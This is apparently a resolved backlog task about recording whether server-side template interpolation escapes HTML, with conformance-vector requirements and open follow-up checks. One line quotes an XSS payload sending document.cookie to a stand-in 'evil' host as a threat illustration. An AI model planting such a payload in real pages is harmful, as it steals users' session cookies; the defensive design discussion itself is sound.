---
bornAs: xesc4pv
kind: task
status: resolved
dateOpened: "2026-09-06"
dateStarted: "2026-12-22"
dateResolved: "2026-12-22"
graduatedTo: none
tags: []
scope:
  - we:conformance-vectors/
  - we:src/_includes/project-webdirectives.njk
  - we:src/_includes/project-webexpressions.njk
  - fui:plugs/webdirectives/ssr/
---

# Pin the webdirectives-ssr escaping contract with a cross-language conformance vector

`interpolate()` writes a resolved mustache value straight into the output HTML with no escaping of `<`, `>`,
`&` or `"`, in every language port. Four separate jurors raised it on frontierui#43 (the Rust foundation,
#2756) and every one of them marked it `introduced: false` — the Rust port is behaviourally identical to the
landed .NET (#2383) and JVM (#2368) twins, which is what the port was asked to be.

The finding that matters is not the escaping decision. It is that **there is no decision recorded anywhere,
and nothing would notice if a port changed its mind.** A juror mutation-tested it: adding proper escaping to
the Rust `interpolate` breaks no existing test, because every interpolation test in every port uses
plain-text values (`"Ada"`, `"café"`). The wire format's escaping policy is currently an implicit assumption
each port re-derives on its own, and three ports agreeing today is luck rather than a contract.

That is a WE-owned gap: the vectors are WE's (#2354 exports them; #2063/#2065 codify the wire format they
grade), and a unilateral change in one port would break parity with the other two.

## Done when

1. **Executable** — a vector interpolating a value containing `<`, `>`, `&` and `"` exists in
   `we:conformance-vectors/webdirectives-ssr.vectors.json` and pins the intended output bytes, whichever way
   the ruling goes.
2. Every port that owns the interpolation directives grades it: the JS reference, .NET (#2383), JVM (#2368)
   and Rust (#2756). A port that does not yet own the directive skips it, as the harness contract already
   allows — it must not falsely pass.
3. The ruling itself is written down where a future port author reads it, not left implicit in a golden.

## The ruling this needs first

Whether SSR interpolation escapes is a real fork, not a bug to fix by reflex:

- **Escape.** The safe default for anything that reaches a browser. `{{ name }}` carrying
  `<script>fetch('//evil/'+document.cookie)</script>` currently renders a live script tag, which is textbook
  stored XSS the moment any interpolated field carries user-influenced text.
- **Do not escape**, and say so loudly. If the directive's contract is "the author controls this data" — the
  templates are authoring sources, not user content — then escaping would corrupt an author's deliberate
  markup, and the ports are already right. This reading needs the contract STATED, plus a named way for an
  author to interpolate untrusted data safely.

The three ports currently implement the second without ever having chosen it. Either answer closes this;
leaving it underived is what does not.

## Not this item

Changing the Rust port's behaviour alone. frontierui#43 deliberately did not, and said why: parity with its
twins is the property it was built for, and one port diverging is strictly worse than three agreeing on an
unstated rule.

## Open review prevention work (PR 7929)

These follow-up tasks remain open; resolving the escaping decision does not certify downstream renderers.

- [ ] **SSR-EXPECTED-ERROR** (WE vectors + every Frontier UI harness): add a mutually exclusive
  `expectedError` outcome alongside successful `expectedHtml`, with NUL, isolated high-surrogate and
  isolated low-surrogate projected keys. Preserve isolated code units in the JSON transport. Grade a rendering
  error and zero emitted keyed-region bytes (including its opening marker), testing an invalid first row and
  a valid row followed by an invalid one. Do not count golden-schema rejection as renderer evidence.
- [ ] **SSR-CONFIG-GATES** (Frontier UI renderers): implement the required `escaping cannot be disabled`
  and `unchecked markup directives escape or report unsupported` tests from the harness contract for every
  supported configuration, legacy raw-output path, missing check and failed check.
- [ ] **FUI-SSR-SKIP-CHECK** (every Frontier UI harness): implement `supported directive failures cannot
  be skipped`, `an all-skipped suite is not conformant` and `conformance reports identify skipped directives`.
  Include throwing supported renderers and byte mismatches. Fail when an allegedly unsupported directive's
  marker is emitted rather than silently crediting a skip. Preserve skipped ids and directive names in reports.
- [ ] **SSR-REFERENCE-PREFLIGHT** (WE CI): on changes to the JSON vectors, run the Frontier UI Node
  reference renderer against the proposed file before landing. Pin and report the renderer revision, report
  every failing vector id, and fail when the renderer checkout/run or report is unavailable. Coordinate the
  prerequisite Frontier UI fixes recorded in backlog 3678 before enabling or landing the new vectors.

Delivered in this repair: escaping vectors for `switch`, `resource:loader` and `defer` placeholders, a
per-directive interpolation coverage gate, and literal expression-like data/key bytes. Renderer and client
execution is owned by Frontier UI and has not been certified by WE's golden tests.
